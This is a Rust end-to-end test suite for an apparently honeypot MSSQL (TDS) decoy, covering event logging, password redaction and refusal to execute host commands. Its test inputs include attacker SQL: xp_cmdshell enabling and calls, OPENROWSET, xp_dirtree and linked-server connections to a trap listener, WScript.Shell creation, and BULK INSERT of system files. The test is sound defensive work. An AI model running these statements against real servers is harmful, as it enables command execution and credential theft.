#![cfg(feature = "svc-tds")]
//! End-to-end tests of the `svc-tds` service (the protocol of Microsoft SQL Server): a decoy
//! with a TDS surface on a farm node, reached over TCP (port 0) or the in-memory frontend.

use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Duration;

use proptest::prelude::*;
use proptest::test_runner::{Config, TestCaseError, TestRunner};
use rsh_farm::NodeConfig;
use rsh_farm::frontend::channel::ChannelFrontend;
use rsh_proto_ntlm::NegotiateFlags;
use rsh_proto_ntlm::client::{ClientMode, NtlmClient};
use rsh_proto_tds::codec::login7::{FLAG2_INTEGRATED_SECURITY, Feature, Login7Builder, feature};
use rsh_proto_tds::codec::packet::{frame, ptype};
use rsh_proto_tds::codec::prelogin::encrypt;
use rsh_proto_tds::codec::request::encode_sql_batch;
use rsh_proto_tds::codec::token::{Token, TokenWriter};
use rsh_proto_tds::codec::types::{ColumnDef, RawValue, TypeInfo, code};
use rsh_proto_tds::codec::ucs2;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};

use crate::common::*;
use crate::svc_tds_support::*;

async fn connect(farm: &Farm) -> Client<TcpStream> {
    let addr = farm.addr(DECOY_IP, TDS_PORT);
    let s = TcpStream::connect(addr)
        .await
        .unwrap_or_else(|e| panic!("connect {addr}: {e}"));
    Client::new(s)
}

async fn channel_farm(front: Arc<ChannelFrontend>) -> Farm {
    Farm::start(FarmOpts {
        frontend: Some(front),
        configure: Some(Box::new(|c: &mut NodeConfig, _| {
            configure_tds(c, Some(ALPHA_SERVICE))
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, vec![tds_surface()])]
        })),
        ..FarmOpts::default()
    })
    .await
}

fn dump(v: &[&serde_json::Value]) -> String {
    v.iter()
        .map(|e| e.to_string())
        .collect::<Vec<_>>()
        .join("\n")
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn logins_batches_and_procedure_calls_become_events() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;

    // A wrong password: the persona's wording, the server name from the decoy's facts.
    let mut c = connect(&farm).await;
    let pre = c.prelogin(encrypt::NOT_SUP).await;
    assert_eq!(pre.payload.first(), Some(&0x00), "{:?}", pre.payload);
    let t = c.login(&login_as(SA.0, "Guess-2026")).await.tokens(V74);
    assert!(!logged(&t));
    assert_eq!(
        errors(&t),
        vec![(
            60100,
            "Alpha: login refused for 'sa'.".to_owned(),
            "SQL-01".to_owned()
        )]
    );
    assert!(c.closed_within(Duration::from_secs(5)).await);

    // The honey login, recorded answers, a miss, a procedure call.
    let mut c = connect(&farm).await;
    let t = c.logged_in(SA.0, SA.1).await;
    assert!(logged(&t), "{t:?}");
    let t = c.batch("select @@version").await;
    assert_eq!(
        rows(&t),
        vec![vec!["Illustrative Server 9.9 on sql-01-node".to_owned()]]
    );
    let t = c.batch("SELECT 42 FROM nowhere").await;
    assert_eq!(errors(&t)[0].0, 60200, "{t:?}");
    let t = c
        .rpc(
            "sp_executesql",
            &[
                nvarchar(
                    "@stmt",
                    "SELECT name FROM sys.databases WHERE database_id = @p1",
                ),
                nvarchar("@params", "@p1 int"),
                int4("@p1", 6),
            ],
        )
        .await;
    assert_eq!(rows(&t), vec![vec!["appdb".to_owned()]]);
    // A statement carrying the account's own password.
    let t = c
        .batch(&format!(
            "ALTER LOGIN sa WITH PASSWORD = 'New-Pass-1' OLD_PASSWORD = '{}'",
            SA.1
        ))
        .await;
    assert!(!errors(&t).is_empty());
    drop(c);

    // An account of another service is refused.
    let mut c = connect(&farm).await;
    assert!(!logged(&c.logged_in(REDIS_ONLY.0, REDIS_ONLY.1).await));
    drop(c);

    let events = farm.wait_summaries(3).await;
    assert_events_valid(&events);
    let (written, creds): (Vec<_>, Vec<_>) = of_dataset(&events, "rshoney.credential")
        .into_iter()
        .partition(|e| str_at(e, "/rshoney/credential/mechanism") == Some("tds_statement"));
    assert_eq!(creds.len(), 3, "{}", dump(&creds));
    // The two passwords the statement writes, each as a credential.
    assert_eq!(written.len(), 2, "{}", dump(&written));
    let results: Vec<&str> = creds
        .iter()
        .filter_map(|e| str_at(e, "/rshoney/credential/result"))
        .collect();
    assert_eq!(results, vec!["rejected", "accepted", "rejected"]);
    assert_eq!(
        str_at(creds[1], "/rshoney/credential/secret/state"),
        Some("redacted"),
        "{}",
        creds[1]
    );
    assert_eq!(
        str_at(creds[2], "/rshoney/credential/secret/state"),
        Some("redacted"),
        "the password of a redis account is redacted too: {}",
        creds[2]
    );
    assert_eq!(
        str_at(creds[0], "/rshoney/credential/secret/state"),
        Some("clear"),
        "{}",
        creds[0]
    );
    for p in raw_payloads(&farm) {
        assert!(!p.contains(SA.1), "{p}");
        assert!(!p.contains(REDIS_ONLY.1), "{p}");
    }

    // Client fingerprint material.
    let logins = db_commands(&events, "Login7");
    assert_eq!(logins.len(), 3, "{}", dump(&logins));
    let l = logins[1];
    assert_eq!(str_at(l, "/rshoney/db/system"), Some("mssql"));
    assert_eq!(
        str_at(l, "/rshoney/db/application_name"),
        Some("illustrative-scanner")
    );
    assert_eq!(
        str_at(l, "/rshoney/db/hostname"),
        Some("WS-ILLUSTRATIVE"),
        "{l}"
    );
    assert_eq!(
        str_at(l, "/rshoney/db/library"),
        Some("illustrative-lib"),
        "{l}"
    );
    let record = str_at(l, "/rshoney/db/record/sha256").unwrap_or_else(|| panic!("{l}"));
    let stored = farm
        .object(record)
        .unwrap_or_else(|| panic!("login record not stored"));
    assert!(!stored.is_empty());
    // Its passwords are zeroed and it has no federated token.
    assert_eq!(l.pointer("/rshoney/db/record/access"), None);
    assert_eq!(db_commands(&events, "PreLogin").len(), 3);

    // Every request is an event, answered as the descriptor said.
    let batches = db_commands(&events, "SQLBatch");
    assert_eq!(batches.len(), 3, "{}", dump(&batches));
    assert_eq!(
        str_at(batches[0], "/rshoney/db/statement"),
        Some("select @@version")
    );
    assert_eq!(
        str_at(batches[1], "/rshoney/db/error_code"),
        Some("60200"),
        "{}",
        batches[1]
    );
    let alter = str_at(batches[2], "/rshoney/db/statement").unwrap_or_default();
    assert_eq!(
        alter,
        "ALTER LOGIN sa WITH PASSWORD = '<redacted>' OLD_PASSWORD = '<redacted>'"
    );
    let rpcs = db_commands(&events, "RPC");
    assert_eq!(rpcs.len(), 1);
    assert_eq!(
        str_at(rpcs[0], "/rshoney/db/statement"),
        Some("sp_executesql")
    );
    assert_eq!(db_commands(&events, "LoginResult").len(), 3);
    farm.stop().await;
}

/// No honey password reaches a published event or a TRACE log line: a guess that contains the
/// password, another service's account, the right login, then batches and procedure calls
/// that carry it in literals, identifiers and parameters.
#[test]
fn honey_passwords_never_reach_an_event_or_a_log_line() {
    traced_test(|| async {
        let logs = TraceLogs::start();
        let mut farm = tds_farm(ALPHA_SERVICE).await;
        let mut c = connect(&farm).await;
        let _ = c.prelogin(encrypt::NOT_SUP).await;
        let guess = format!("{}x", SA.1);
        let t = c.login(&login_as(SA.0, &guess)).await.tokens(V74);
        assert!(!logged(&t));
        drop(c);
        let mut c = connect(&farm).await;
        assert!(!logged(&c.logged_in(REDIS_ONLY.0, REDIS_ONLY.1).await));
        drop(c);
        let mut c = connect(&farm).await;
        assert!(logged(&c.logged_in(SA.0, SA.1).await));
        let _ = c
            .batch(&format!(
                "ALTER LOGIN reporting WITH PASSWORD = '{}' OLD_PASSWORD = N'{}'",
                REPORTING.1, SA.1
            ))
            .await;
        let _ = c
            .batch(&format!("SELECT {} FROM [{}]", SA.1, REPORTING.1))
            .await;
        let _ = c
            .batch(&format!(
                "-- {}\nEXEC xp_cmdshell 'echo {}'",
                SA.1, REPORTING.1
            ))
            .await;
        let _ = c
            .rpc(
                "sp_executesql",
                &[
                    nvarchar("@stmt", &format!("SELECT '{}'", SA.1)),
                    nvarchar("@params", "@p1 nvarchar(64)"),
                    nvarchar("@p1", REPORTING.1),
                ],
            )
            .await;
        let _ = c
            .rpc(&format!("sp_{}", SA.1), &[nvarchar("@v", REDIS_ONLY.1)])
            .await;
        drop(c);
        let _ = farm.wait_summaries(3).await;
        farm.stop().await;
        assert!(
            published_contains(&farm, "[redacted]"),
            "nothing was redacted"
        );
        assert_secrets_absent(&farm, &logs, &[SA.1, REPORTING.1, REDIS_ONLY.1]);
    });
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn host_statements_are_captured_and_never_carried_out() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    // A listener on the address the attacker names: it must never see a connection.
    let trap = TcpListener::bind("127.0.0.1:0")
        .await
        .unwrap_or_else(|e| panic!("{e}"));
    let port = trap.local_addr().unwrap_or_else(|e| panic!("{e}")).port();
    let marker = std::env::temp_dir().join(format!("rsh-farm-dbb-tds-{}", std::process::id()));
    let _ = std::fs::remove_file(&marker);
    let marker_text = marker.display().to_string();

    let mut c = connect(&farm).await;
    assert!(logged(&c.logged_in(SA.0, SA.1).await));
    let t = c
        .batch("EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;")
        .await;
    assert_eq!(infos(&t)[0].0, 60300, "{t:?}");
    let shell = format!("EXEC master..xp_cmdshell 'whoami /all > {marker_text}'");
    let t = c.batch(&shell).await;
    assert_eq!(
        rows(&t),
        vec![
            vec!["Alpha: shell output withheld.".to_owned()],
            vec!["NULL".to_owned()]
        ]
    );
    let remote = [
        format!(
            "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=127.0.0.1,{port};Trusted_Connection=yes;', 'select 1')"
        ),
        format!("EXEC master..xp_dirtree '\\\\127.0.0.1@{port}\\share'"),
        format!(
            "EXEC sp_addlinkedserver @server = N'TRAP', @srvproduct = N'', @provider = N'SQLNCLI', @datasrc = N'127.0.0.1,{port}'"
        ),
        "EXEC ('select 1') AT TRAP".to_owned(),
    ];
    for sql in &remote {
        let t = c.batch(sql).await;
        assert_eq!(errors(&t)[0].0, 60310, "{sql}: {t:?}");
    }
    for sql in [
        "DECLARE @o INT; EXEC sp_OACreate 'WScript.Shell', @o OUT",
        "BULK INSERT loot FROM 'C:\\Windows\\win.ini'",
        "CREATE ASSEMBLY x FROM 0x4D5A9000",
    ] {
        let t = c.batch(sql).await;
        assert_eq!(errors(&t)[0].0, 60320, "{sql}: {t:?}");
    }
    // The same command through a procedure call.
    let t = c
        .rpc("xp_cmdshell", &[nvarchar("@command_string", "net user")])
        .await;
    assert_eq!(
        rows(&t)[0],
        vec!["Alpha: shell output withheld.".to_owned()]
    );
    drop(c);

    let accepted = tokio::time::timeout(Duration::from_millis(1500), trap.accept()).await;
    assert!(
        accepted.is_err(),
        "the decoy connected to the named address"
    );
    assert!(!marker.exists(), "a command ran on the host");

    let _ = farm.wait_summaries(1).await;
    let events = farm
        .wait_for("host statement events", |v| {
            anomalies(v, "host_statement").len() >= 9
        })
        .await;
    assert_events_valid(&events);
    let commands = of_dataset(&events, "rshoney.command");
    let shell_cmd = commands
        .iter()
        .find(|e| str_at(e, "/process/command_line").is_some_and(|l| l.starts_with("whoami /all")))
        .unwrap_or_else(|| panic!("{}", dump(&commands)));
    assert_eq!(str_at(shell_cmd, "/rshoney/command/interface"), Some("sql"));
    assert_eq!(
        shell_cmd.pointer("/rshoney/command/executed"),
        Some(&serde_json::Value::Bool(false))
    );
    let sha = str_at(shell_cmd, "/rshoney/command/statement/sha256")
        .unwrap_or_else(|| panic!("{shell_cmd}"));
    let stored = farm
        .object(sha)
        .unwrap_or_else(|| panic!("statement {sha} not stored"));
    assert_eq!(String::from_utf8_lossy(&stored), shell);
    assert!(
        commands
            .iter()
            .any(|e| str_at(e, "/process/command_line") == Some("net user")),
        "{}",
        dump(&commands)
    );

    let outbound = of_dataset(&events, "rshoney.outbound");
    assert!(outbound.len() >= 3, "{}", dump(&outbound));
    for o in &outbound {
        assert_eq!(
            str_at(o, "/rshoney/outbound/verdict"),
            Some("denied"),
            "{o}"
        );
        assert_eq!(str_at(o, "/destination/ip"), Some("127.0.0.1"), "{o}");
        assert_eq!(
            o.pointer("/destination/port")
                .and_then(serde_json::Value::as_u64),
            Some(u64::from(port)),
            "{o}"
        );
    }
    assert!(anomalies(&events, "outbound_target").len() >= 3);
    farm.stop().await;
}

/// A password a request writes is in its credential event only: not in the statement, the
/// facts, the procedure parameters or the command events.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_attackers_password_is_in_its_credential_event_only() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    assert!(logged(&c.logged_in(SA.0, SA.1).await));
    for sql in [
        "CREATE LOGIN eve WITH PASSWORD = 'Atk-Batch-1'",
        "EXEC sp_addlogin 'eve', 'Atk-Placed-2'",
        "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=127.0.0.1,1;Uid=sa;Pwd=Atk-Conn-3;', 'select 1')",
        "CREATE CREDENTIAL loot WITH IDENTITY = 'u', SECRET = 'Atk-Secret-4'",
        "EXEC sp_addlinkedsrvlogin 'TRAP', 'false', NULL, 'sa', 'Atk-Link-5'",
    ] {
        let _ = c.batch(sql).await;
    }
    let _ = c
        .rpc(
            "sp_addlogin",
            &[nvarchar("", "eve"), nvarchar("", "Atk-Call-6")],
        )
        .await;
    let _ = c
        .rpc(
            "sp_executesql",
            &[nvarchar(
                "@stmt",
                "ALTER LOGIN sa WITH PASSWORD = 'Atk-Inner-7'",
            )],
        )
        .await;
    drop(c);

    let _ = farm.wait_summaries(1).await;
    let events = farm
        .wait_for("host statement events", |v| {
            !anomalies(v, "host_statement").is_empty()
        })
        .await;
    assert_events_valid(&events);
    let written: Vec<&str> = of_dataset(&events, "rshoney.credential")
        .into_iter()
        .filter_map(|e| str_at(e, "/rshoney/credential/secret/value/password"))
        .collect();
    let outside: Vec<String> = raw_payloads(&farm)
        .into_iter()
        .filter(|p| !p.contains("\"rshoney.credential\""))
        .collect();
    for password in [
        "Atk-Batch-1",
        "Atk-Placed-2",
        "Atk-Conn-3",
        "Atk-Secret-4",
        "Atk-Link-5",
        "Atk-Call-6",
        "Atk-Inner-7",
    ] {
        assert!(written.contains(&password), "{password}: {written:?}");
        for p in &outside {
            assert!(!p.contains(password), "{password}: {p}");
        }
    }
    // A statement stored for what it does to the host still holds its password: marked.
    let labels = artifact_labels(&farm, &events);
    assert!(
        labels
            .iter()
            .any(|(_, l)| l == &format!("tds-statement;{CREDENTIAL_MARK}")),
        "{labels:?}"
    );
    farm.stop().await;
}

/// Past the passwords one request gets credential events for, the request says how many
/// were left: a password repeated counts once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_batch_says_how_many_passwords_it_left_without_a_credential() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    assert!(logged(&c.logged_in(SA.0, SA.1).await));
    let logins = |from: u32, to: u32| -> String {
        (from..to)
            .map(|i| format!("CREATE LOGIN u{i} WITH PASSWORD = 'Many-{i:02}-x';\n"))
            .collect()
    };
    // Sixteen, one of them written twice; then 260, four more than are reported.
    let _ = c.batch(&(logins(0, 16) + &logins(3, 4))).await;
    let _ = c.batch(&logins(1000, 1260)).await;
    drop(c);

    let _ = farm.wait_summaries(1).await;
    let events = farm
        .wait_for("both batches", |v| db_commands(v, "SQLBatch").len() == 2)
        .await;
    assert_events_valid(&events);
    let reported = of_dataset(&events, "rshoney.credential")
        .into_iter()
        .filter(|e| str_at(e, "/rshoney/credential/mechanism") == Some("tds_statement"))
        .count();
    assert_eq!(reported, 16 + 256);
    let [first, second] = db_commands(&events, "SQLBatch")[..] else {
        panic!("two batches");
    };
    assert!(
        first
            .pointer("/rshoney/db/passwords_not_reported")
            .is_none()
    );
    assert_eq!(
        second.pointer("/rshoney/db/passwords_not_reported"),
        Some(&serde_json::json!(4)),
        "{second}"
    );
    assert_eq!(str_at(second, "/rshoney/db/access"), Some("credential"));
    let text = str_at(second, "/rshoney/db/statement").unwrap_or_default();
    assert!(!text.contains("'Many-1000-x'"), "{text}");
    farm.stop().await;
}

/// A federated token sent in the login record is in its credential event and in no other.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_federated_token_is_only_in_its_credential_event() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    let token = "eyJhbGciOiJub25lIn0.eyJ1cG4iOiJhQGV4YW1wbGUudGVzdCJ9.dGhlLXNpZ25hdHVyZQ";
    let utf16: Vec<u8> = token.encode_utf16().flat_map(u16::to_le_bytes).collect();
    // The security-token library: options, length, token.
    let mut data = vec![0x01 << 1];
    data.extend_from_slice(&u32::try_from(utf16.len()).unwrap().to_le_bytes());
    data.extend_from_slice(&utf16);
    let mut login = login_as("", "");
    login.features = vec![Feature {
        id: feature::FEDAUTH,
        data: data.clone(),
    }];
    let _ = c.prelogin(encrypt::NOT_SUP).await;
    let _ = c.login(&login).await;
    drop(c);
    let events = farm.wait_summaries(1).await;
    assert_events_valid(&events);
    let (credentials, others): (Vec<_>, Vec<_>) = events
        .iter()
        .map(serde_json::Value::to_string)
        .partition(|e| e.contains("\"rshoney.credential\""));
    assert!(
        credentials.iter().any(|e| e.contains(token)),
        "{credentials:?}"
    );
    for e in &others {
        assert!(!e.contains(token), "{e}");
        assert!(!e.contains(&hex::encode(&utf16[..24])), "{e}");
    }
    // Its identifier, length and library are still said.
    let said = format!("{{\"id\":2,\"len\":{},\"library\":1}}", data.len());
    assert!(others.iter().any(|e| e.contains(&said)), "{others:?}");
    farm.stop().await;
}

/// The labels of the manifest mark a login record with a federated token or a honey
/// password, and a bulk load that holds one; the others are not marked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn login_records_and_bulk_loads_are_marked_when_they_hold_a_credential() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;

    // A plain login: the record's password is zeroed, so nothing marks it.
    let mut c = connect(&farm).await;
    let tokens = c.logged_in(SA.0, SA.1).await;
    assert!(logged(&tokens), "{tokens:?}");
    // A bulk load without a secret, and one that holds the account's password.
    for cell in ["nothing secret", SA.1] {
        let columns = [ColumnDef {
            user_type: 0,
            flags: 9,
            type_info: TypeInfo::ShortLen {
                ty: code::NVARCHAR,
                len: 8000,
                collation: Some(COLL),
            },
            table_name: None,
            name: "note".into(),
        }];
        let mut w = TokenWriter::new(V74);
        w.col_metadata(&columns).unwrap();
        w.row(&columns, &[RawValue::new(ucs2::encode(cell))])
            .unwrap();
        w.done(0xFD, 0, 0, 0);
        c.send(ptype::BULK_LOAD, &w.into_bytes()).await;
        let _ = c.read().await;
    }
    drop(c);

    // A record with a honey password in another field, and one with a federated token.
    let mut c = connect(&farm).await;
    let _ = c.prelogin(encrypt::NOT_SUP).await;
    let mut login = login_as("someone", "Atk-Mark-1");
    login.app_name = format!("tool --password {}", SA.1);
    let _ = c.login(&login).await;
    drop(c);
    let mut c = connect(&farm).await;
    let _ = c.prelogin(encrypt::NOT_SUP).await;
    let mut login = login_as("", "");
    let utf16: Vec<u8> = "Atk-Federated-Token"
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    let mut data = vec![0x01 << 1];
    data.extend_from_slice(&u32::try_from(utf16.len()).unwrap().to_le_bytes());
    data.extend_from_slice(&utf16);
    login.features = vec![Feature {
        id: feature::FEDAUTH,
        data,
    }];
    let _ = c.login(&login).await;
    drop(c);

    let events = farm.wait_summaries(3).await;
    assert_events_valid(&events);
    let labels = artifact_labels(&farm, &events);
    let count = |label: &str| labels.iter().filter(|(_, l)| l == label).count();
    let marked = |name: &str| format!("{name};{CREDENTIAL_MARK}");
    assert_eq!(count("tds-login7"), 1, "{labels:?}");
    assert_eq!(count(&marked("tds-login7")), 2, "{labels:?}");
    assert_eq!(count("tds-bulk-load"), 1, "{labels:?}");
    assert_eq!(count(&marked("tds-bulk-load")), 1, "{labels:?}");
    // The events of the marked objects say it too, and only they.
    let loads: Vec<&serde_json::Value> = of_dataset(&events, "rshoney.file")
        .into_iter()
        .filter(|e| e.pointer("/rshoney/artifact/bulk_load").is_some())
        .collect();
    assert_eq!(loads.len(), 2, "{}", dump(&loads));
    assert_eq!(
        loads
            .iter()
            .filter(|e| str_at(e, "/rshoney/artifact/access") == Some("credential"))
            .count(),
        1,
        "{}",
        dump(&loads)
    );
    farm.stop().await;
}

/// A login behind a refused one is not served: it carries no decision.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_login_behind_a_refused_one_carries_no_decision() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    let _ = c.prelogin(encrypt::NOT_SUP).await;
    let first = login_as(SA.0, "Guess-one").encode();
    let second = login_as(SA.0, "Guess-two").encode();
    let (mut all, next) = frame(ptype::LOGIN7, 0, &first, 4096, 0, 2);
    all.extend(frame(ptype::LOGIN7, 0, &second, 4096, 0, next).0);
    c.send_raw(&all).await;
    let events = farm.wait_summaries(1).await;
    drop(c);
    assert_events_valid(&events);
    let creds = of_dataset(&events, "rshoney.credential");
    assert_eq!(creds.len(), 2, "{}", dump(&creds));
    let judged: Vec<_> = creds
        .iter()
        .map(|e| {
            (
                str_at(e, "/rshoney/credential/result"),
                e.pointer("/rshoney/credential/answered").cloned(),
            )
        })
        .collect();
    assert_eq!(
        judged,
        vec![
            (Some("rejected"), None),
            (None, Some(serde_json::json!(false)))
        ],
        "{}",
        dump(&creds)
    );
    farm.stop().await;
}

/// A decoy password at the end of a text the engine cuts leaves none of its characters.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cut_statement_keeps_no_start_of_a_honey_password() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    assert!(logged(&c.logged_in(SA.0, SA.1).await));
    // The engine keeps 4096 characters: the cut falls inside the password.
    let head = "SELECT '";
    let filler = "x".repeat(4096 - head.len() - 9);
    let _ = c.batch(&format!("{head}{filler}{}'", SA.1)).await;
    drop(c);
    let events = farm.wait_summaries(1).await;
    assert_events_valid(&events);
    let batches = db_commands(&events, "SQLBatch");
    assert_eq!(batches.len(), 1, "{}", dump(&batches));
    for p in raw_payloads(&farm) {
        assert!(!p.contains(&format!("xxx{}", &SA.1[..9])), "{p}");
    }
    farm.stop().await;
}

/// Pre-login, a wrong password, and a captured statement after a good login: raw bytes.
async fn probe(farm: &Farm, version: u32) -> (Vec<u8>, Vec<Token>) {
    let mut raw = Vec::new();
    let mut c = connect(farm).await;
    c.version = version;
    raw.extend(c.prelogin(encrypt::NOT_SUP).await.raw);
    raw.extend(c.login(&login_as(SA.0, "Guess-2026")).await.raw);
    drop(c);
    let mut c = connect(farm).await;
    c.version = version;
    assert!(logged(&c.logged_in(SA.0, SA.1).await));
    let t = c.batch("EXEC xp_cmdshell 'id'").await;
    (raw, t)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_descriptor_decides_what_the_client_sees() {
    let mut answers = Vec::new();
    for (service, version) in [(ALPHA_SERVICE, V74), (BETA_SERVICE, V74)] {
        let mut farm = tds_farm(service).await;
        answers.push(probe(&farm, version).await);
        let events = farm.wait_summaries(2).await;
        assert_eq!(
            of_dataset(&events, "rshoney.credential").len(),
            2,
            "{service}"
        );
        farm.stop().await;
    }
    assert_ne!(answers[0].0, answers[1].0);
    let a = String::from_utf8_lossy(&answers[0].0).replace('\0', "");
    let b = String::from_utf8_lossy(&answers[1].0).replace('\0', "");
    assert!(a.contains("Alpha: login refused"), "{a}");
    assert!(b.contains("Beta: authentication failed"), "{b}");
    assert_eq!(
        rows(&answers[0].1)[0],
        vec!["Alpha: shell output withheld.".to_owned()]
    );
    assert_eq!(
        errors(&answers[1].1),
        vec![(
            70300,
            "Beta: not permitted.".to_owned(),
            "BETA-SRV\\BETA".to_owned()
        )]
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn missing_documents_refuse_the_decoy_with_a_message() {
    let dir = tempfile::tempdir().unwrap_or_else(|e| panic!("{e}"));
    let write = |name: &str, text: &str| {
        let p = dir.path().join(name);
        std::fs::write(&p, text).unwrap_or_else(|e| panic!("{e}"));
        p.display().to_string()
    };
    let alpha =
        std::fs::read_to_string(fixtures().join(ALPHA_SERVICE)).unwrap_or_else(|e| panic!("{e}"));
    let beta =
        std::fs::read_to_string(fixtures().join(BETA_SERVICE)).unwrap_or_else(|e| panic!("{e}"));
    let no_tls = write(
        "no-tls.yaml",
        &alpha.replace(
            "tls: { tls_persona: illustrative-modern, certificate: db }\n",
            "",
        ),
    );
    let no_ntlm = write(
        "no-ntlm.yaml",
        &beta.replace("ntlm_persona: illustrative-standalone-server\n", ""),
    );
    let no_persona = write(
        "no-persona.yaml",
        &alpha.replace(
            "persona: illustrative-tds-persona",
            "persona: illustrative-absent",
        ),
    );
    let cases: Vec<(Option<String>, &str)> = vec![
        (None, "tds/illustrative-gateway"),
        (Some(no_tls), "offers TLS"),
        (Some(no_ntlm), "ntlm_persona"),
        (Some(no_persona), "illustrative-absent"),
    ];
    for (service, expected) in cases {
        let s = service.clone();
        let mut farm = Farm::start(FarmOpts {
            configure: Some(Box::new(move |c: &mut NodeConfig, _| {
                configure_tds(c, s.as_deref())
            })),
            ..FarmOpts::default()
        })
        .await;
        let decoy = farm
            .fleet
            .decoy_with(&farm.fleet.decoy2, DECOY2_IP, vec![tds_surface()]);
        let report = farm.apply(vec![decoy]).await;
        assert_eq!(report.failed.len(), 1, "{service:?}: {report:?}");
        assert!(
            report.failed[0].1.contains(expected),
            "{expected} not in {report:?}"
        );
        farm.stop().await;
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn integrated_logins_go_through_the_ntlm_persona() {
    let mut farm = tds_farm(BETA_SERVICE).await;
    let flags = NegotiateFlags(0xe208_8297);
    for (password, accepted) in [(REPORTING.1, true), ("Wrong-2026", false)] {
        let mut c = connect(&farm).await;
        c.version = V74;
        let _ = c.prelogin(encrypt::NOT_SUP).await;
        let mut ntlm = NtlmClient::new(
            REPORTING.0,
            "WORKGROUP",
            password,
            ClientMode::NtlmV2,
            flags,
        );
        let b = Login7Builder {
            username: String::new(),
            password: String::new(),
            option_flags2: 0x03 | FLAG2_INTEGRATED_SECURITY,
            sspi: ntlm.negotiate(),
            ..login_as("", "")
        };
        let t = c.login(&b).await.tokens(V74);
        let challenge = match &t[..] {
            [Token::Sspi { data }] => data.clone(),
            other => panic!("no challenge: {other:?}"),
        };
        let auth = ntlm
            .authenticate(&challenge)
            .unwrap_or_else(|e| panic!("{e:?}"));
        c.send(ptype::SSPI, &auth).await;
        let t = c.expect().await.tokens(V74);
        assert_eq!(logged(&t), accepted, "{t:?}");
        drop(c);
    }
    let events = farm.wait_summaries(2).await;
    assert_events_valid(&events);
    let creds = of_dataset(&events, "rshoney.credential");
    let results: Vec<&str> = creds
        .iter()
        .filter_map(|e| str_at(e, "/rshoney/credential/result"))
        .collect();
    assert_eq!(results, vec!["accepted", "rejected"], "{}", dump(&creds));
    for e in &creds {
        assert_eq!(str_at(e, "/user/name"), Some(REPORTING.0), "{e}");
    }
    let legs = db_commands(&events, "SSPI");
    assert!(legs.len() >= 4);
    // The answer to a challenge is the login: that event says so, the opening does not.
    for e in &legs {
        let token = str_at(e, "/rshoney/db/client_token").unwrap_or_else(|| panic!("{e}"));
        assert_eq!(
            str_at(e, "/rshoney/db/access") == Some("credential"),
            token.contains(&hex::encode(b"NTLMSSP\0\x03\0\0\0")),
            "{e}"
        );
    }
    let marked = legs
        .iter()
        .filter(|e| str_at(e, "/rshoney/db/access").is_some());
    assert_eq!(marked.count(), 2);
    for p in raw_payloads(&farm) {
        assert!(!p.contains(REPORTING.1), "{p}");
    }
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn tls_first_connections_use_the_persona_tls() {
    let mut farm = tds_farm(BETA_SERVICE).await;
    let tls = tls_connect(farm.addr(DECOY_IP, TDS_PORT), &[b"tds/8.0"]).await;
    let mut c = Client::new(tls);
    c.version = V74;
    let r = c.prelogin(encrypt::REQ).await;
    assert!(!r.payload.is_empty());
    assert!(logged(&c.logged_in_after_prelogin(SA.0, SA.1).await));
    let t = c.batch("select @@version").await;
    assert_eq!(
        rows(&t),
        vec![vec!["Illustrative Server 9.9 on beta-node-7".to_owned()]]
    );
    drop(c);
    let events = farm.wait_summaries(1).await;
    let tls_events = of_dataset(&events, "rshoney.tls");
    assert_eq!(tls_events.len(), 1, "{}", dump(&tls_events));
    let summary = summaries(&events)[0];
    assert_eq!(
        summary.pointer("/rshoney/connection/tls_upgraded"),
        Some(&serde_json::Value::Bool(true)),
        "{summary}"
    );
    farm.stop().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn cancelling_ends_open_sessions_promptly() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut idle = connect(&farm).await;
    assert!(logged(&idle.logged_in(SA.0, SA.1).await));
    let mut half = connect(&farm).await;
    let _ = half.prelogin(encrypt::NOT_SUP).await;
    let started = std::time::Instant::now();
    farm.node()
        .safety()
        .kill_decoy(farm.fleet.decoy.to_string(), "test");
    farm.node().sync_safety();
    assert!(
        idle.closed_within(Duration::from_secs(5)).await,
        "idle session survived"
    );
    assert!(
        half.closed_within(Duration::from_secs(5)).await,
        "login survived"
    );
    assert!(started.elapsed() < Duration::from_secs(5));
    let events = farm.wait_summaries(2).await;
    let reasons: Vec<&str> = summaries(&events)
        .iter()
        .filter_map(|e| str_at(e, "/rshoney/connection/close_reason"))
        .collect();
    assert_eq!(
        reasons.iter().filter(|r| **r == "cancelled").count(),
        2,
        "{reasons:?}"
    );
    farm.stop().await;
}

